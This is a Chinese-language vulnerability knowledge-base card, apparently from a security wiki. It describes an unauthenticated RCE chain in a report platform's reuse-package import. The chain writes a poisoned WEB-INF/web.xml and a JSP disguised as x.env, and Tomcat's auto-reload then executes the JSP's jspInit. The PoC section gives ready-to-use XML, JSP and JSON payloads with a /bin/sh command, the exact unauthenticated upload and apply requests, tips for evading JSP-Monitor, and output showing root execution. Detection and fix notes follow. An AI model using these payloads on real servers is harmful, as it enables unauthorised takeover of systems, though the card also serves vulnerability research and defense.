---
id: web-java-component-reportserver-reuse-attachment-webxml-jspinit-reload-rce
title: 某报表平台复用包附件层任意 WEB-INF 写入：SafeImportIO 白名单放行 .xml/.env，投毒 WEB-INF/web.xml（jsp-file→x.env + load-on-startup）→ Tomcat 检测 web.xml 变化重载 → jspInit 执行 RCE（无触发请求）
type: scenario
domain: web
path: web/java/component
technique: reportserver-reuse-attachment-webxml-jspinit-reload-rce
tags:
- java
- component
- reportserver
- tomcat
- web-xml
- jsp-file
- load-on-startup
- jspinit
- file-write
- auth-bypass
- unauthenticated
- upload
- rce
cve: []
severity: critical
confidence: medium
affected_versions: 引擎 < 11.5.16 或 wysiwyg 大屏插件 < 4.15.0（原文：漏洞版本 11.5.15 + 插件 4.13.0；修复需引擎 11.5.16 与插件 4.15.0 同时升级）
status: draft
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/web/java/component/web-java-component-reportserver-reuse-attachment-webxml-jspinit-reload-rce/
draft: false
kb_aliases:
- 附件层任意 WEB-INF 写入
- SafeImportIO 写 web.xml
- AttachmentLayer.json
- web.xml 投毒 jspInit
- load-on-startup jspInit 执行
- web.xml 变化触发重载
- 复用包附件层出口
- jsp-file x.env
- 无触发请求 RCE
---

## 一句话结论

同一条未授权复用包导入链（`tplPath=reportlets` 归一化空串放行，见出口 A 卡）的附件层：`AttachmentLayer.json` 逐条列出 `exportPath → originPath`，`SafeImportIO.write` 把包内文件写到 `WEB-INF/<originPath>`。路径检查只禁 `..`、空串、NUL 与 `classes/lib/plugins` 目录名，后缀白名单里 `xml`、`env` 都在——于是可以把投毒的 `WEB-INF/web.xml`（`<jsp-file>/WEB-INF/x.env</jsp-file>` + `<load-on-startup>1</load-on-startup>`）和 `WEB-INF/x.env`（`jspInit()` 声明块）一次写进应用。该产品本体不带 web.xml（servlet 走注解注册），写入即生效；由 Tomcat 管理的应用在 `WEB-INF/web.xml` 变化时自动重载，重载时 Jasper 预编译 jsp-file 并在 load-on-startup 下调用 `jspInit` → 命令执行。全程无 Cookie / Token、无需任何触发请求。

## 原理

- **入口与鉴权**：与出口 A 相同（`DuchampTemplateRequestChecker` 把归一化后的空 `tplPath` 当匿名模板访问放行；upload `.mfvs` 拿 id → apply 生效）。
- **附件层污点链**：`BizLayerImporterChain.apply` 先处理附件：`AttachmentLayerBean bean = reusePack.getBizLayer().getAttachmentLayer().getInfo()`（来自 `content/biz/attachments/AttachmentLayer.json`）→ 对每个 `AttachmentInfoBean`：`attachmentLayer.getDirectory().read(a.getExportPath())` → `SafeImportIO.write(a.getOriginPath(), data)`。
- **`SafeImportIO.write` 的三步**：① `ReuseFileUtils.checkInvalidPath(path)` → `BaseWebUtils.isStrictInvalidResourcePath`：拒绝空串/NUL、`..` 子串、`127.0.0.1`/`localhost` 的 URL；`ReuseFileUtils` 再拒 `classes` / `lib` / `plugins` 目录名；② `FileSecurityChecker.check(data, getSuffix(path))`：黑名单 + 魔数 + 后缀白名单 `FILE_HEADER_WHITE_LIST`（geojson env fedge svg cpt fvs frm json js css xml txt，另有按魔数放行的图片/视频/压缩包）；③ `WorkContext.getWorkResource().write(path, data)`（`new File(WEB-INF 根 + path)` 直接写）。`.jsp`、`.jar`、`.class` 都不在名单里，但 `web.xml` 与 `x.env` 都在。
- **写入范围**：路径不含 `..` 即不能出 `WEB-INF`；绝对路径会被拼成 `WEB-INF/tmp/...` 这类形式；WEB-INF 根下任何位置都能写，包括 `web.xml`。文件系统层不做规范化，出厂镜像的 WEB-INF 内也没有软链接可借。
- **为什么 web.xml 生效**：该产品本体不自带 `WEB-INF/web.xml`（servlet 走注解注册），写入的是一个全新文件。Tomcat 的 `ContextConfig` 监听 `WEB-INF/web.xml` 变化：对由 Tomcat 管理的应用（放在 `webapps/` 下自动部署，或由 `conf/Catalina/localhost/` 描述符部署），web.xml 一变就 `StandardContext.reload`，与 `reloadable` 无关。
- **投毒 web.xml 的两个元素**：`<servlet><servlet-name>xs</servlet-name><jsp-file>/WEB-INF/x.env</jsp-file><load-on-startup>1</load-on-startup></servlet>`。`ContextConfig.convertJsp` 对 `jsp-file` 把 servlet 类设为 `org.apache.jasper.servlet.JspServlet`；`load-on-startup` 让 servlet 在部署/重载期初始化，Jasper 把 `x.env` 当 JSP 编译，`jspInit()` 执行。**不需要 `url-pattern`/`servlet-mapping`**：执行发生在初始化阶段，不是请求驱动。
- **x.env 内容**（jspInit 声明块）：`<%! public void jspInit() { try { Runtime.getRuntime().exec(new String[]{"/bin/sh","-c","<命令>"}).waitFor(); } catch (Throwable t) {} } %>`
- **为什么不触发 JSP-Monitor**：JSP 藏在 `WEB-INF` 下、后缀是 `.env` 而不是 `.jsp`，既过后缀白名单，又在 JSP-Monitor 监控范围之外。
- **不破坏原功能**：web.xml 不含 `metadata-complete`，注解扫描照常，重启后登录页仍 200。
- **时间线**（公开复现记录）：apply 后约 8 秒 `StandardContext.reload` 开始重载，约 64 秒后完成，同一秒输出文件落地 uid=0(root)（RestartCount=0，无触发请求）。
- **ops 镜像例外**：官方 ops 镜像的 `/webroot` 直接写在 `server.xml` 里、`appBase="none"`，该应用不受 Tomcat 部署管理，web.xml 变化没有监听者；实测给 /webroot 加 `reloadable="true"` 后改 web.xml 仍无重载（只监听 classes 与 lib）。在 ops 镜像上纯附件只能植入等重启；先用 H2 植入写一个上下文描述符（见 autoDeploy 卡），应用转为 Tomcat 管理后，附件层也会自动重载。
- **四个写入口的能力错位**：附件导入（WEB-INF 内、自定文件名、后缀白名单）、实体导入（同套检查）、V1 导入（`<path>/mainContentFile.fvs`，可 `../` 出 WEB-INF，文件名写死，无后缀检查）、数据层导入（`reportlets/<path>/appdata.mv.db`，可穿越，文件名写死）。能出 WEB-INF 的两行文件名写死，能自定文件名的两行出不了 WEB-INF——所以 web.xml 路线与 H2 复制路线各有其位。
- **证据口径**：本卡链条来自公开复现记录（含实测输出），原文作者本机只在修复版上反转三处拦截后验证了出口 A（数据连接层），附件层与类实例化出口未在本机复跑。
- **修复**：引擎 11.5.16 + 插件 4.15.0（同出口 A）。

## 触发条件

- 同出口 A 的入口条件（大屏插件、版本 < 11.5.16 / < 4.15.0、`/view/duchamp/**` 匿名可达）。
- 应用由 Tomcat 部署管理（非 ops 镜像 `appBase="none"` 的 /webroot）；Tomcat 默认的 web.xml 监听/重载行为可用。
- 应用进程对 `WEB-INF` 可写（官方镜像 root）。

## 利用步骤

1. 构造复用包：`content/biz/attachments/web.xml`（投毒描述符）、`content/biz/attachments/x.env`（jspInit 声明块）、`content/biz/attachments/AttachmentLayer.json`：`{"attachInfos":[{"exportPath":"web.xml","originPath":"web.xml"},{"exportPath":"x.env","originPath":"x.env"}],"staticInfos":[]}`；其余清单同出口 A。
2. 未授权 upload（`tplPath=reportlets`，props.name 用普通名字如 `apwn`）→ 得 id。
3. 未授权 apply（`tplPath=reportlets&id=<id>&path=apwnout`）→ 附件层落盘 `WEB-INF/web.xml` 与 `WEB-INF/x.env`。
4. 等待 Tomcat 自动重载（最长 180s，每 6s 探测回读文件）。
5. `GET /webroot/attach_poc_readback.txt` 回读命令输出（无需触发请求，命令在重载时已执行）。

## PoC

```xml
<!-- content/biz/attachments/web.xml → WEB-INF/web.xml -->
<web-app xmlns="http://xmlns.jcp.org/xml/ns/javaee" version="3.1">
  <servlet>
    <servlet-name>xs</servlet-name>
    <jsp-file>/WEB-INF/x.env</jsp-file>
    <load-on-startup>1</load-on-startup>
  </servlet>
</web-app>
```

```jsp
<!-- content/biz/attachments/x.env → WEB-INF/x.env -->
<%! public void jspInit() {
  try { Runtime.getRuntime().exec(new String[]{"/bin/sh","-c","(id; hostname) > /usr/local/tomcat/webapps/webroot/attach_poc_readback.txt 2>&1"}).waitFor(); }
  catch (Throwable t) {}
} %>
```

```json
// content/biz/attachments/AttachmentLayer.json
{"attachInfos":[{"exportPath":"web.xml","originPath":"web.xml"},
                {"exportPath":"x.env","originPath":"x.env"}],"staticInfos":[]}
```

```text
### 1) 未授权上传（包内已含毒 web.xml 与 x.env）—— 200 {"id":"<uuid>"}
POST /webroot/decision/view/duchamp/reuse/item?tplPath=reportlets&resourceType=mfvs&groupPath=%5B%5D&props=%7B%22name%22%3A%22apwn%22%2C%22structureVersion%22%3A%222.0%22%2C%22envVersion%22%3A%2211.0%22%7D
Content-Type: multipart/form-data; boundary=----poc114516

------poc114516
Content-Disposition: form-data; name="file"; filename="p.mfvs"
Content-Type: application/octet-stream

<ZIP 字节>
------poc114516--

### 2) 未授权 apply —— 附件层落盘，之后等 Tomcat 自己重载
POST /webroot/decision/view/duchamp/reuse/apply/v2/tpl?tplPath=reportlets&id=<uuid>&path=apwnout

### 3) 回读（无需触发请求）—— 200
GET /webroot/attach_poc_readback.txt
```

```text
# 实测输出（公开复现记录）
[1] upload  -> 200  id=<uuid>
[2] apply   -> 200  {"applySuccess":true,...}
[3] 等待 Tomcat 自动重载并执行(最长 180s, 每 6s 探测回读文件)...
    命令已执行（无需任何触发请求）:
PWN-ATTACH-LAYER-RCE
uid=0(root) gid=0(root) groups=0(root)
```

## 变体与关联

- **只写 web.xml 触发重载 vs 写描述符触发 autoDeploy**：本卡是「受管应用的 web.xml 变化 → reload」；若应用不受 Tomcat 管理（ops 镜像 `appBase="none"`），改走 [[web-java-component-tomcat-autodeploy-context-descriptor-webxml-jspinit-implant]]（写 `conf/Catalina/localhost/*.xml` 描述符 + 同样的 web.xml/x.env）。
- **与既有 Tomcat 卡的区别**：[[web-java-component-tomcat-webxml-overwrite-jsp-file-webshell]] 也是覆盖 `WEB-INF/web.xml` + `jsp-file` + `load-on-startup`，但它的入口是「有可控路径的 XML 上传」，且要配 `url-pattern`、访问映射路由由请求触发；本卡的入口是未授权复用包附件层（白名单放行 xml/env），执行发生在重载期 `jspInit`，不需要 url-pattern 与触发请求，并给出 ops 镜像 `appBase="none"` 的例外边界。
- **与出口 A/C 的关系**：同一鉴权绕过与 upload/apply 状态机的三个出口——数据连接层（出口 A）、附件层（出口 B，本卡）、模板类实例化（出口 C）。
- **实体导入同套检查**：实体导入（CPTInnerImporter/FVSInnerImporter）与附件共用同一套路径/后缀检查，也能写 WEB-INF 内白名单后缀文件，但解析失败会回滚删除本次写入的文件。

## 检测与防御

- 网络侧：同出口 A（`tplPath=reportlets` 匿名请求、upload/apply 成对、`props` 含 INIT 关键字）。
- 主机侧：`WEB-INF/web.xml` 出现（本体不带）；`WEB-INF` 下新增 `.env`/`.txt` 或内容含 `jspInit` 声明块的文件；`WEB-INF/x.env`、`WEB-INF/logs` 下二进制内容；`webroot/attach_poc_readback.txt` 等回读文件。
- 日志：`StandardContext.reload`（中文 locale：「已开始重新加载」/`standardContext.reloadingStarted`/`reloadingCompleted`）、JSP-Monitor、`HostConfig.deployDescriptor`。
- 防御：升级引擎 11.5.16 + 插件 4.15.0；限制 `/view/duchamp/**` 的 `tplPath=reportlets` 匿名访问；对 `WEB-INF` 下新增文件做完整性监控；把 `web.xml` 出现/变化视为高危事件。
- 处置：清理 `WEB-INF/web.xml`、`WEB-INF/x.env`；重启后确认未再生（毒 web.xml 重启后会被重新读取）。
